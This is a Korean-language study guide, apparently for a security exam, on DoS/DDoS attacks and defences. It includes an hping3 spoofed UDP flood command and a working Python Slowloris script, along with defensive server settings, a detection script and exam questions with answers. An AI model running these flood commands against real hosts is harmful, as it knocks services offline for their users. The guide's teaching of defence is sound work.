# 05. DoS/DDoS 공격 기법

## 📋 개요

DoS(Denial of Service)는 시스템 자원을 고갈시켜 정상적인 서비스를 방해하는 공격이며, DDoS(Distributed DoS)는 다수의 공격원을 이용한 분산 공격입니다. SYN Flooding, Smurf, DNS Amplification 등 다양한 기법이 존재합니다.

## 📚 상세 내용

### 1. DoS vs DDoS

**공격 구조 비교**:

```mermaid
graph TB
    subgraph "DoS (Denial of Service)"
        A1[단일 공격자] -->|대량 트래픽| T1[대상 서버]
        T1 -->|자원 고갈| D1[서비스 거부]
    end
    
    subgraph "DDoS (Distributed DoS)"
        M[공격자<br/>Master] --> B1[봇넷 1]
        M --> B2[봇넷 2]
        M --> B3[봇넷 3]
        M --> B4[봇넷 N...]
        
        B1 -->|분산 공격| T2[대상 서버]
        B2 --> T2
        B3 --> T2
        B4 --> T2
        
        T2 -->|자원 고갈| D2[서비스 거부]
    end
    
    style A1 fill:#ffcdd2
    style M fill:#ffcdd2
    style D1 fill:#ffcdd2
    style D2 fill:#ffcdd2
```

### 2. SYN Flooding

**공격 원리** (이미 2번 파일에서 다룸, 추가 설명):

```mermaid
sequenceDiagram
    participant A as 공격자
    participant S as 서버
    participant Q as Half-Open<br/>Connection Queue
    
    loop 대량 SYN 전송
        A->>S: SYN (위조된 소스 IP)
        S->>Q: 연결 대기 저장
        S->>A: SYN+ACK (응답 없음)
    end
    
    Note over Q: Queue 가득 참
    
    participant L as 정상 사용자
    L->>S: SYN (정상 연결 시도)
    S->>L: 연결 거부 (Queue Full)
    
    style Q fill:#ffcdd2
```

**방어 기법**:
```bash
# SYN Cookies 활성화
sysctl -w net.ipv4.tcp_syncookies=1

# SYN backlog 증가
sysctl -w net.ipv4.tcp_max_syn_backlog=8192

# SYN-ACK 재전송 감소
sysctl -w net.ipv4.tcp_synack_retries=2

# 연결 타임아웃 감소
sysctl -w net.ipv4.tcp_syn_retries=3
```

### 3. Smurf Attack

**공격 원리**:

```mermaid
flowchart LR
    A[공격자] -->|ICMP Echo Request<br/>소스 IP: 피해자 IP<br/>목적지: 브로드캐스트| N[네트워크<br/>192.168.1.255]
    
    N --> H1[호스트 1]
    N --> H2[호스트 2]
    N --> H3[호스트 3]
    N --> H4[호스트 N...]
    
    H1 -->|ICMP Echo Reply| V[피해자]
    H2 --> V
    H3 --> V
    H4 --> V
    
    V -->|대량 응답으로<br/>대역폭 고갈| D[서비스 거부]
    
    style A fill:#ffcdd2
    style V fill:#ffcdd2
    style D fill:#ffcdd2
```

**증폭 비율**: 1:N (네트워크 내 호스트 수만큼 증폭)

**방어 기법**:
```bash
# ICMP 브로드캐스트 응답 비활성화
sysctl -w net.ipv4.icmp_echo_ignore_broadcasts=1

# 라우터에서 Directed Broadcast 차단
# Cisco 라우터
(config-if)# no ip directed-broadcast

# ICMP Rate Limiting
iptables -A INPUT -p icmp --icmp-type echo-request \
    -m limit --limit 1/s -j ACCEPT
iptables -A INPUT -p icmp --icmp-type echo-request -j DROP
```

### 4. DNS Amplification (DRDoS)

**공격 원리**:

```mermaid
sequenceDiagram
    participant A as 공격자
    participant D as Open DNS<br/>Resolver
    participant V as 피해자
    
    Note over A: 작은 쿼리 (60 bytes)
    A->>D: DNS Query<br/>소스 IP: 피해자 IP<br/>"ANY example.com"
    
    Note over D: 큰 응답 (3000 bytes)
    D->>V: DNS Response<br/>(50배 증폭)
    
    Note over A: 수천 개 DNS 서버 이용
    loop 반복 공격
        A->>D: DNS Query
        D->>V: DNS Response
    end
    
    Note over V: 대역폭 고갈
    
    style A fill:#ffcdd2
    style V fill:#ffcdd2
```

**증폭 비율**: 최대 50~100배

**공격 예시** (교육용):
```bash
# dig를 이용한 ANY 쿼리
dig @8.8.8.8 ANY example.com

# hping3를 이용한 공격 시뮬레이션
sudo hping3 --udp -p 53 --data 60 --flood \
    --spoof 피해자IP DNS서버IP
```

**방어 기법**:
```bash
# DNS 서버 설정 (BIND)
# /etc/named.conf
options {
    # Recursive 쿼리 제한
    recursion no;
    
    # Rate Limiting
    rate-limit {
        responses-per-second 5;
        window 5;
    };
    
    # 신뢰할 수 있는 네트워크만 허용
    allow-query { 192.168.1.0/24; };
};

# Response Rate Limiting (RRL)
# Cloudflare, Google DNS 등 사용
```

### 5. HTTP Flood (Layer 7 DDoS)

**공격 유형**:

```mermaid
graph TB
    subgraph "HTTP GET Flood"
        A1[봇넷] -->|대량 GET 요청| W1[웹 서버]
        W1 -->|CPU/메모리 고갈| D1[서비스 거부]
    end
    
    subgraph "Slowloris"
        A2[공격자] -->|느린 HTTP 요청<br/>연결 유지| W2[웹 서버]
        W2 -->|연결 풀 고갈| D2[서비스 거부]
    end
    
    subgraph "HTTP POST Flood"
        A3[봇넷] -->|대용량 POST| W3[웹 서버]
        W3 -->|대역폭/처리 고갈| D3[서비스 거부]
    end
    
    style D1 fill:#ffcdd2
    style D2 fill:#ffcdd2
    style D3 fill:#ffcdd2
```

**Slowloris 공격**:
```python
# Slowloris 개념 (교육용)
import socket
import time

target = "example.com"
port = 80

# 다수의 연결 생성
sockets = []
for i in range(200):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((target, port))
    s.send(b"GET / HTTP/1.1\r\n")
    s.send(b"Host: example.com\r\n")
    sockets.append(s)

# 연결 유지 (완전한 요청 보내지 않음)
while True:
    for s in sockets:
        s.send(b"X-a: b\r\n")
    time.sleep(10)
```

**방어 기법**:
```bash
# Apache 설정
# /etc/apache2/apache2.conf
Timeout 30
KeepAliveTimeout 5
MaxKeepAliveRequests 100

# mod_reqtimeout 활성화
RequestReadTimeout header=20-40,MinRate=500 body=20,MinRate=500

# Nginx 설정
# /etc/nginx/nginx.conf
limit_req_zone $binary_remote_addr zone=one:10m rate=1r/s;
limit_conn_zone $binary_remote_addr zone=addr:10m;

server {
    limit_req zone=one burst=5;
    limit_conn addr 10;
}
```

### 6. DDoS 방어 전략

**다층 방어 아키텍처**:

```mermaid
graph TD
    I[인터넷] --> CDN[CDN/Cloud<br/>Cloudflare, Akamai]
    CDN --> FW[방화벽<br/>Rate Limiting]
    FW --> IPS[IPS/IDS<br/>패턴 탐지]
    IPS --> LB[로드 밸런서<br/>트래픽 분산]
    LB --> S1[서버 1]
    LB --> S2[서버 2]
    LB --> S3[서버 N...]
    
    style CDN fill:#c8e6c9
    style FW fill:#c8e6c9
    style IPS fill:#c8e6c9
    style LB fill:#c8e6c9
```

**방어 기법 요약**:

| 계층 | 방어 기법 | 도구/기술 |
|------|----------|----------|
| Network (L3/L4) | Rate Limiting, Blackholing | iptables, BGP Blackhole |
| Transport (L4) | SYN Cookies, Connection Limits | sysctl, firewall |
| Application (L7) | WAF, CAPTCHA, Rate Limiting | ModSecurity, Cloudflare |
| Infrastructure | CDN, Load Balancing, Auto-scaling | AWS Shield, Cloudflare |

## 🔗 출처 및 참고자료

1. **보안 기관**:
   - [US-CERT DDoS Quick Guide](https://www.cisa.gov/)
   - [Cloudflare DDoS Threat Report](https://www.cloudflare.com/)

2. **표준 문서**:
   - RFC 4987 (TCP SYN Flooding Attacks)

## 💡 핵심 과제

### 과제 1: DDoS 공격 탐지
```bash
#!/bin/bash
# ddos_detector.sh

echo "=== SYN Flood 탐지 ==="
netstat -an | grep SYN_RECV | wc -l

echo -e "\n=== 연결 수 Top 10 IP ==="
netstat -an | grep ESTABLISHED | \
    awk '{print $5}' | cut -d: -f1 | sort | uniq -c | sort -rn | head -10

echo -e "\n=== HTTP 요청 수 Top 10 IP ==="
tail -1000 /var/log/apache2/access.log | \
    awk '{print $1}' | sort | uniq -c | sort -rn | head -10
```

### 과제 2: Rate Limiting 설정
```bash
# iptables로 Rate Limiting
iptables -A INPUT -p tcp --dport 80 -m state --state NEW \
    -m recent --set
iptables -A INPUT -p tcp --dport 80 -m state --state NEW \
    -m recent --update --seconds 60 --hitcount 20 -j DROP
```

### 과제 3: DNS Amplification 방지
```bash
# BIND DNS 서버 보안 설정
cat >> /etc/named.conf << EOF
options {
    recursion no;
    rate-limit {
        responses-per-second 10;
    };
    allow-query { localhost; 192.168.1.0/24; };
};
EOF
```

## 📝 주요 기출문제

### 문제 1 (2022년 기출)
**문제**: DNS 증폭 DDoS 공격(DNS Amplification)의 특징은?

1. 작은 쿼리로 큰 응답을 유도하여 트래픽 증폭
2. DNS 서버의 비밀번호를 탈취
3. DNS 캐시를 삭제
4. 도메인 등록 정보 변조

**정답**: 1번

**해설**: DNS Amplification은 작은 DNS 쿼리(60 bytes)로 큰 응답(3000 bytes)을 유도하여 50~100배 트래픽을 증폭시키는 DRDoS 공격입니다.

---

### 문제 2 (2024년 기출)
**문제**: Smurf Attack의 방어 방법으로 적절한 것은?

1. HTTPS 사용
2. ICMP 브로드캐스트 응답 비활성화
3. 강력한 비밀번호 설정
4. 방화벽에서 모든 ICMP 차단

**정답**: 2번

**해설**: `net.ipv4.icmp_echo_ignore_broadcasts=1` 설정으로 ICMP 브로드캐스트 요청에 대한 응답을 비활성화합니다.

---

### 문제 3 (2023년 기출)
**문제**: DDoS 공격과 DoS 공격의 주요 차이점은?

1. 공격 대상의 수
2. 공격원의 수
3. 사용하는 프로토콜
4. 공격 시간

**정답**: 2번

**해설**: DoS는 단일 공격원, DDoS는 다수의 분산된 공격원(봇넷)을 사용합니다.

---

### 문제 4 (2024년 기출)
**문제**: Slowloris 공격의 특징은?

1. 대량의 SYN 패킷 전송
2. 느린 HTTP 요청으로 연결 유지
3. DNS 서버 과부하
4. 암호화 키 탈취

**정답**: 2번

**해설**: Slowloris는 HTTP 요청을 천천히 보내 서버의 연결 풀을 고갈시키는 Layer 7 DDoS 공격입니다.

---

### 문제 5 (2023년 기출)
**문제**: DDoS 방어를 위한 CDN의 역할은?

1. 트래픽 분산 및 악성 트래픽 필터링
2. 데이터베이스 암호화
3. 사용자 인증
4. 파일 백업

**정답**: 1번

**해설**: CDN은 지리적으로 분산된 서버를 통해 트래픽을 분산하고, 악성 트래픽을 필터링하여 DDoS 공격을 완화합니다.

---

## 🎯 학습 체크리스트

- [ ] DoS와 DDoS의 차이점 이해
- [ ] SYN Flooding 공격 및 SYN Cookies 방어
- [ ] Smurf Attack 원리 및 방어
- [ ] DNS Amplification 증폭 원리
- [ ] HTTP Flood 및 Slowloris 이해
- [ ] 다층 방어 아키텍처 구축
- [ ] Rate Limiting 설정 방법
